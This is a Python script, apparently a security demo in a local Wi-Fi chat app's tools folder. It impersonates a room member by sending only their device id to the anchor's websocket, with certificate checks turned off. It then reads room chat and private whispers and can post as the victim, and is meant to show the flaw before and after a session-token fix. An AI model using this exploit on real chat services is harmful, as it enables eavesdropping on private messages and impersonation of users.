"""
Attack demo: pretend to be another member using only their device id.

Device ids are not secret: every member sees everyone's id in the member list.
This script opens the room socket and says "I am <victim id>".

Before the session-token fix: the anchor believes it. We read the room chat
and the victim's whispers, and we can send messages as the victim.
After the fix: the anchor asks for the victim's secret token, so it refuses us.

Usage (on any laptop on the same Wi-Fi):
  python tools/attack.py <anchor IP> <victim device id> [--send "text"]
"""
import argparse
import asyncio
import json
import ssl

import aiohttp


async def attack(host: str, victim: str, send: str | None, seconds: float) -> None:
    url = f"wss://{host}:8443/ws/room"
    no_check = ssl.create_default_context()
    no_check.check_hostname = False
    no_check.verify_mode = ssl.CERT_NONE  # the anchor's certificate is self-signed

    async with aiohttp.ClientSession() as session:
        async with session.ws_connect(url, ssl=no_check) as ws:
            print(f"[attacker] connecting as {victim} (no token)")
            await ws.send_str(json.dumps({"type": "auth", "deviceId": victim}))
            try:
                async with asyncio.timeout(seconds):
                    async for msg in ws:
                        frame = json.loads(msg.data)
                        kind = frame.get("type")
                        if kind == "welcome":
                            names = [m["name"] for m in frame["members"]]
                            print(f"[attacker] ACCEPTED as {victim}. Members: {names}")
                            if send:
                                await ws.send_str(json.dumps({"type": "send", "to": "room", "seq": 1, "body": send}))
                        elif kind == "message":
                            to = "the room" if frame["to"] == "room" else "a whisper"
                            print(f"[attacker] read ({to}) {frame['fromName']}: {frame['body']}")
                        elif kind == "error":
                            print(f"[attacker] REFUSED: {frame['reason']}")
                        else:
                            print(f"[attacker] {kind}")
            except TimeoutError:
                pass
            print(f"[attacker] socket closed: {ws.close_code}" if ws.closed else "[attacker] done")


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("host", help="the anchor Mac's Wi-Fi address")
    p.add_argument("victim", help="the victim's device id (seen in the member list)")
    p.add_argument("--send", help="also send this message as the victim")
    p.add_argument("--seconds", type=float, default=30, help="how long to listen")
    a = p.parse_args()
    asyncio.run(attack(a.host, a.victim, a.send, a.seconds))
